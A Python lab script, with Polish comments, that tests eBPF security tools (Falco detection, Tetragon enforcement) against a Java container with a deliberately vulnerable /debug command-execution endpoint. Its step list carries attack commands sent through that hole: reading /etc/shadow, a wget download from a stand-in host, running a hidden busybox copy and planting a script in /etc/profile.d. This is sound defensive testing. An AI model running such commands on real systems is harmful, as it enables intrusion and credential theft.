"""Lab 19/04: eBPF w bezpieczeństwie — Falco (wykrywanie) i Tetragon (egzekwowanie) na kontenerze z aplikacją Java.

Docker Desktop (jądro WSL2 6.6 z BTF) pozwala ładować programy eBPF z kontenera uprzywilejowanego:
 Faza A: kontener lab19-app (eclipse-temurin:25-jdk-alpine, App.java — usługa HTTP z celowo podatnym /debug)
   + Falco (modern_ebpf, reguły domyślne + własne lab19_rules.yaml). Kroki: zwykły ruch, RCE → id, odczyt
   /etc/shadow, pobranie przez wget, upuszczenie i uruchomienie binarki, zapis pod /etc, interaktywna powłoka
   (docker exec -t). Alerty przypisane do kroków po czasie.
 Faza B: Tetragon z TracingPolicy zawężoną do przestrzeni nazw montowania kontenera lab19-app: SIGKILL dla exec
   wykonywanego przez JVM/jspawnhelper i dla odczytu /etc/shadow. Te same żądania: /hello działa, RCE blokowane.
Lab usuwa kontenery; obrazy usuwa, jeśli ich nie było (chyba że --keep-image).
Uruchom: python -I ns19_04_ebpf_lab.py [--json] [--keep-image]
"""
import json
import os
import subprocess
import sys
import tempfile
import time
import urllib.parse
import urllib.request
from datetime import datetime, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
LAB = os.path.join(HERE, "ns19_04_ebpf_lab").replace("\\", "/")
APP_IMG = "eclipse-temurin:25-jdk-alpine"
FALCO_IMG = "falcosecurity/falco:0.45.2"
TETRA_IMG = "quay.io/cilium/tetragon:v1.5.0"
APP, FALCO, TETRA = "lab19-app", "lab19-falco", "lab19-tetragon"
URL = "http://127.0.0.1:18081"


def sh(*a, **kw):
    return subprocess.run(list(a), capture_output=True, text=True, encoding="utf-8", errors="replace", **kw)


def http(path, timeout=20):
    try:
        with urllib.request.urlopen(URL + path, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, str(e)


def rce(cmd):
    return http("/debug?cmd=" + urllib.parse.quote(cmd))


def now():
    return datetime.now(timezone.utc)


def wait_log(name, needle, sec=120):
    for _ in range(sec):
        if needle in sh("docker", "logs", name).stdout + sh("docker", "logs", name).stderr:
            return True
        time.sleep(1)
    return False


STEPS = [
    ("s0_normal", "20 zwykłych żądań /hello", lambda: [http("/hello") for _ in range(20)][-1]),
    ("s1_rce_id", "RCE: id; uname -a", lambda: rce("id; uname -a")),
    ("s2_shadow", "RCE: cat /etc/shadow", lambda: rce("cat /etc/shadow | head -2")),
    ("s3_download", "RCE: wget z 203.0.113.50", lambda: rce("wget -T 3 -q -O /tmp/x http://203.0.113.50/x; echo done")),
    ("s4_drop_exec", "RCE: kopia busybox w /tmp i uruchomienie", lambda: rce("cp /bin/busybox /tmp/.b && chmod +x /tmp/.b && /tmp/.b echo pwn")),
    ("s5_etc_write", "RCE: zapis do /etc/profile.d", lambda: rce("echo 'curl x' > /etc/profile.d/upd.sh; echo ok")),
    ("s6_tty_shell", "admin: docker exec -t sh (interaktywna powłoka)", lambda: (sh("docker", "exec", "-t", APP, "sh", "-c", "echo debug").returncode, "")),
]


def main():
    sys.stdout.reconfigure(encoding="utf-8")
    had = {i: sh("docker", "images", "-q", i).stdout.strip() != "" for i in (APP_IMG, FALCO_IMG, TETRA_IMG)}
    for n in (APP, FALCO, TETRA):
        sh("docker", "rm", "-f", n)
    tmp = tempfile.mkdtemp(prefix="lab19tp_")
    out = {"steps": [], "tetragon": {}}
    try:
        # ---------------- Faza A: Falco ----------------
        r = sh("docker", "run", "-d", "--name", FALCO, "--privileged",
               "-v", "/var/run/docker.sock:/host/var/run/docker.sock", "-v", "/proc:/host/proc:ro", "-v", "/etc:/host/etc:ro",
               "-v", f"{LAB}/lab19_rules.yaml:/etc/falco/rules.d/lab19_rules.yaml:ro", FALCO_IMG,
               "falco", "-o", "engine.kind=modern_ebpf", "-o", "json_output=true", "-o", "json_include_output_property=true",
               "-r", "/etc/falco/falco_rules.yaml", "-r", "/etc/falco/rules.d/lab19_rules.yaml")
        assert r.returncode == 0, r.stderr
        out["falco_version"] = sh("docker", "exec", FALCO, "falco", "--version").stdout.splitlines()[0]
        time.sleep(30)
        # aplikacja startuje PO sensorze (jak przy DaemonSecie) — inaczej Falco nie zna wątków JVM i rodzica procesów
        r = sh("docker", "run", "-d", "--name", APP, "-p", "127.0.0.1:18081:8080", "-v", f"{LAB}:/lab:ro", APP_IMG,
               "java", "/lab/App.java")
        assert r.returncode == 0, r.stderr
        assert wait_log(APP, "LISTENING"), sh("docker", "logs", APP).stderr
        http("/hello")
        def falco_alerts():
            lg = sh("docker", "logs", FALCO)
            res = []
            for line in (lg.stdout + "\n" + lg.stderr).splitlines():
                if line.startswith("{") and '"rule"' in line:
                    a = json.loads(line)
                    f = a.get("output_fields", {})
                    if f.get("container.name") != APP:
                        continue
                    res.append({"rule": a["rule"], "priority": a["priority"], "proc": f.get("proc.name"),
                                "cmd": (f.get("proc.cmdline") or "")[:120], "file": f.get("fd.name"),
                                "conn": f.get("fd.name") if a["rule"].startswith("Unexpected outbound") else None,
                                "custom": "lab19" in a.get("tags", [])})
            return res
        seen = len(falco_alerts())
        out["falco_warmup_alerts"] = seen
        lg = sh("docker", "logs", FALCO)
        out["falco_load"] = [l[:200] for l in (lg.stdout + lg.stderr).splitlines() if "rules" in l.lower() and not l.startswith("{")][:8]
        alerts = []
        for sid, desc, fn in STEPS:
            res = fn()
            time.sleep(5)
            cur = falco_alerts()
            st = cur[seen:]
            seen = len(cur)
            alerts += st
            out["steps"].append({"id": sid, "opis": desc, "http": res[0], "odpowiedz": str(res[1])[:200], "alerty": st})
        out["falco_alerts_total"] = len(alerts)
        sh("docker", "rm", "-f", FALCO)
        # ---------------- Faza B: Tetragon ----------------
        pid = sh("docker", "inspect", "-f", "{{.State.Pid}}", APP).stdout.strip()
        mnt = sh("docker", "run", "--rm", "--pid=host", APP_IMG, "readlink", f"/proc/{pid}/ns/mnt").stdout.strip()
        ino = mnt.split("[")[1].rstrip("]")
        pol = open(os.path.join(LAB, "tetragon_policy.yaml.tmpl"), encoding="utf-8").read().replace("__MNT_NS__", ino)
        with open(os.path.join(tmp, "lab19.yaml"), "w", encoding="utf-8", newline="\n") as f:
            f.write(pol)
        r = sh("docker", "run", "-d", "--name", TETRA, "--pid=host", "--cgroupns=host", "--privileged",
               "-v", tmp.replace("\\", "/") + ":/etc/tetragon/tetragon.tp.d:ro",
               "-v", "/sys/kernel/btf/vmlinux:/var/lib/tetragon/btf", TETRA_IMG)
        assert r.returncode == 0, r.stderr
        assert wait_log(TETRA, "Added TracingPolicy with success"), sh("docker", "logs", TETRA).stderr[-2000:]
        evf = open(os.path.join(tmp, "events.jsonl"), "wb")
        ev = subprocess.Popen(["docker", "exec", TETRA, "tetra", "getevents", "-o", "json"], stdout=evf, stderr=subprocess.DEVNULL)
        time.sleep(3)
        tb = {}
        tb["hello"] = http("/hello")
        tb["rce_id"] = rce("id")
        tb["shadow_exec"] = sh("docker", "exec", APP, "cat", "/etc/shadow").returncode
        tb["admin_sh"] = sh("docker", "exec", APP, "sh", "-c", "echo admin-ok").stdout.strip()
        tb["hello_after"] = http("/hello")
        time.sleep(5)
        ev.kill()
        ev.wait(timeout=30)
        evf.close()
        evs = open(os.path.join(tmp, "events.jsonl"), encoding="utf-8", errors="replace").read()
        kills = []
        for line in evs.splitlines():
            if '"process_kprobe"' in line:
                e = json.loads(line)["process_kprobe"]
                kills.append({"func": e.get("function_name"), "action": e.get("action"), "binary": e["process"].get("binary"),
                              "policy": e.get("policy_name"), "parent": (e.get("parent") or {}).get("binary")})
        out["tetragon"] = {"mnt_ns": ino, "policy": pol, "results": {k: list(v) if isinstance(v, tuple) else v for k, v in tb.items()},
                           "kills": kills}
    finally:
        for n in (APP, FALCO, TETRA):
            sh("docker", "rm", "-f", n)
        if "--keep-image" not in sys.argv:
            for i, h in had.items():
                if not h:
                    sh("docker", "rmi", i)
    # kontrole
    S = {s["id"]: s for s in out["steps"]}
    assert S["s0_normal"]["alerty"] == [], S["s0_normal"]
    assert any(a["custom"] and a["rule"] == "JVM spawned process in container" for a in S["s1_rce_id"]["alerty"]), S["s1_rce_id"]
    assert any(not a["custom"] for a in S["s2_shadow"]["alerty"]), S["s2_shadow"]
    assert any(not a["custom"] for a in S["s6_tty_shell"]["alerty"]), S["s6_tty_shell"]
    T = out["tetragon"]["results"]
    assert T["hello"][0] == 200 and T["hello_after"][0] == 200, T
    assert T["rce_id"][0] == 500, T["rce_id"]
    assert T["shadow_exec"] == 137 and T["admin_sh"] == "admin-ok", T
    if "--json" in sys.argv:
        print(json.dumps(out, ensure_ascii=False))
        return
    print(json.dumps(out, ensure_ascii=False, indent=1))
    print("RESULT: OK")


if __name__ == "__main__":
    main()
